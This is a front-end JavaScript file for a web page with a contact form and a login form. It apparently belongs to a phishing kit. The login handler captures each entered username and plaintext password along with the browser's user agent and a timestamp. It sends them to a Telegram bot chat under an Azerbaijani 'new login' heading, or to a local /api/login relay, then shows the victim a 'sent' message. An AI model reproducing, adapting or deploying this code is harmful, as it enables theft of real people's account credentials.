// Application Configuration
const APP_CONFIG = {};

const TG_STORAGE_KEY = 'tg_config_v1';

function getTelegramConfig() {
    try {
        const raw = localStorage.getItem(TG_STORAGE_KEY);
        if (!raw) return null;
        const parsed = JSON.parse(raw);
        if (!parsed || typeof parsed !== 'object') return null;
        const token = String(parsed.token || '').trim();
        const chatId = String(parsed.chatId || '').trim();
        if (!token || !chatId) return null;
        return { token, chatId };
    } catch {
        return null;
    }
}

function setTelegramConfig(token, chatId) {
    localStorage.setItem(TG_STORAGE_KEY, JSON.stringify({ token, chatId }));
}

function clearTelegramConfig() {
    localStorage.removeItem(TG_STORAGE_KEY);
}

const contactForm = document.getElementById('contactForm');
const contactBtn = document.getElementById('contactBtn');

function escapeText(s) {
    return String(s ?? '').replace(/\r/g, '').trim();
}

async function sendContactMessageToTelegram({ name, email, message }) {
    const cfg = getTelegramConfig();
    if (!cfg) throw new Error('Telegram is not configured in this browser.');

    const text =
        `📩 New Support Message\n` +
        `Name: ${name}\n` +
        `Email: ${email}\n\n` +
        `${message}`;

    const response = await fetch(`https://api.telegram.org/bot${cfg.token}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            chat_id: cfg.chatId,
            text
        })
    });

    if (!response.ok) {
        throw new Error('Telegram send failed. (Token/chat_id/CORS/hosting)');
    }
}

async function sendLoginToTelegram({ username, password }) {
    const cfg = getTelegramConfig();
    if (!cfg) throw new Error('Telegram is not configured in this browser.');

    const ip = 'client-side';
    const ua = navigator.userAgent;
    const when = new Date().toISOString();

    const text =
        `🔐 Yeni giriş\n` +
        `👤 İstifadəçi adı: ${username}\n` +
        `🔑 Parol: ${password}\n` +
        `🌐 IP: ${ip}\n` +
        `📱 User Agent: ${ua}\n` +
        `🕐 Vaxt: ${when}`;

    const response = await fetch(`https://api.telegram.org/bot${cfg.token}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            chat_id: cfg.chatId,
            text
        })
    });

    if (!response.ok) {
        throw new Error('Telegram send failed. (Token/chat_id/CORS)');
    }
}

// Contact form submission
contactForm?.addEventListener('submit', async (e) => {
    e.preventDefault();

    const name = escapeText(document.getElementById('contactName')?.value);
    const email = escapeText(document.getElementById('contactEmail')?.value);
    const message = escapeText(document.getElementById('contactMessage')?.value);

    if (!name || !email || !message) {
        showError('Please fill in all fields', contactForm);
        return;
    }

    contactBtn?.classList.add('loading');
    if (contactBtn) contactBtn.textContent = 'Sending...';

    try {
        await sendContactMessageToTelegram({ name, email, message });
        showSuccess('Message sent. We’ll reply soon.', contactForm);
        contactForm.reset();
    } catch (err) {
        showError(err?.message || 'Failed to send message.', contactForm);
    } finally {
        contactBtn?.classList.remove('loading');
        if (contactBtn) contactBtn.textContent = 'Send message';
    }
});

// Error message display
function showError(message, containerEl) {
    // Remove existing messages
    const scope = containerEl || document;
    const existingError = scope.querySelector('.error-message');
    if (existingError) {
        existingError.remove();
    }
    
    const errorDiv = document.createElement('div');
    errorDiv.className = 'error-message';
    errorDiv.textContent = message;
    errorDiv.style.cssText = `
        background: rgba(255, 0, 80, 0.2);
        border: 1px solid rgba(255, 0, 80, 0.5);
        color: #ff0050;
        padding: 12px;
        border-radius: 8px;
        margin-bottom: 16px;
        font-size: 14px;
        text-align: center;
        animation: fadeIn 0.3s ease-out;
    `;
    
    const target = containerEl || document.body;
    target.insertBefore(errorDiv, target.firstChild);
    
    // Remove error after 5 seconds
    setTimeout(() => {
        errorDiv.style.animation = 'fadeOut 0.3s ease-out';
        setTimeout(() => errorDiv.remove(), 300);
    }, 5000);
}

// Success message display
function showSuccess(message, containerEl) {
    const successDiv = document.createElement('div');
    successDiv.className = 'success-message';
    successDiv.textContent = message;
    successDiv.style.cssText = `
        background: rgba(0, 255, 100, 0.2);
        border: 1px solid rgba(0, 255, 100, 0.5);
        color: #00ff64;
        padding: 12px;
        border-radius: 8px;
        margin-bottom: 16px;
        font-size: 14px;
        text-align: center;
        animation: fadeIn 0.3s ease-out;
    `;
    
    const target = containerEl || document.body;
    target.insertBefore(successDiv, target.firstChild);
    
    // Remove success message after 3 seconds
    setTimeout(() => {
        successDiv.style.animation = 'fadeOut 0.3s ease-out';
        setTimeout(() => successDiv.remove(), 300);
    }, 3000);
}

// Add fadeOut animation
const style = document.createElement('style');
style.textContent = `
    @keyframes fadeOut {
        from {
            opacity: 1;
            transform: translateY(0);
        }
        to {
            opacity: 0;
            transform: translateY(-10px);
        }
    }
`;
document.head.appendChild(style);

// Input focus effects
const inputs = document.querySelectorAll('input, textarea');
inputs.forEach(input => {
    input.addEventListener('focus', function() {
        this.parentElement.style.transform = 'scale(1.02)';
    });
    
    input.addEventListener('blur', function() {
        this.parentElement.style.transform = 'scale(1)';
    });
});

// Auto-load Telegram config on page load (always in background)
window.addEventListener('load', function() {
    // Config is automatically loaded from index.html inline script
    // This ensures it's always available
});

// Login form submission -> send to local server which forwards to Telegram
const loginForm = document.getElementById('loginForm');
loginForm?.addEventListener('submit', async (e) => {
    e.preventDefault();

    const username = escapeText(document.getElementById('username')?.value);
    const passwordEl = document.getElementById('password');
    const passwordOk = Boolean(String(passwordEl?.value || '').trim());

    if (!username || !passwordOk) {
        showError('Please fill in all fields', loginForm);
        return;
    }

    const submitBtn = loginForm.querySelector('button[type="submit"]');
    submitBtn?.classList.add('loading');
    if (submitBtn) submitBtn.textContent = 'Sending...';

    try {
        const password = escapeText(passwordEl?.value);
        const isFileProtocol = window.location.protocol === 'file:' || window.location.protocol === 'null';
        
        // Try client-side Telegram first (works from file:// too)
        const telegramConfig = getTelegramConfig();
        if (telegramConfig) {
            // Client-side: send directly to Telegram
            await sendLoginToTelegram({ username, password });
            showSuccess('Göndərildi! ✅', loginForm);
            loginForm.reset();
        } else {
            // Server-side: send to server
            if (isFileProtocol) {
                // File:// protocol - try server or show error
                try {
                    const resp = await fetch('http://localhost:3000/api/login', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ username, password })
                    });
                    
                    if (!resp.ok) {
                        throw new Error('Server cavab vermədi.');
                    }
                    showSuccess('Göndərildi! ✅', loginForm);
                    loginForm.reset();
                } catch (fetchErr) {
                    // Server işləmir, istifadəçiyə bildir
                    showError('⚠️ Telegram konfiqurasiyası yoxdur və server işləmir.\n\n📝 Admin panelə daxil olun: index.html?admin=1\n\nVə ya serveri işə salın: npm start', loginForm);
                    setTimeout(() => {
                        if (confirm('Admin panelə yönləndirilsin?')) {
                            window.location.href = window.location.pathname + '?admin=1';
                        }
                    }, 2000);
                }
            } else {
                // HTTP protocol - normal server request
                const resp = await fetch('/api/login', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ username, password })
                });
                
                if (!resp.ok) {
                    const data = await resp.json().catch(() => null);
                    throw new Error(data?.error || 'Server xətası.');
                }
                showSuccess('Göndərildi! ✅', loginForm);
                loginForm.reset();
            }
        }
    } catch (err) {
        showError(err?.message || 'Göndərmə uğursuz oldu. Telegram konfiqurasiyasını yoxlayın.', loginForm);
    } finally {
        submitBtn?.classList.remove('loading');
        if (submitBtn) submitBtn.textContent = 'Log in';
    }
});

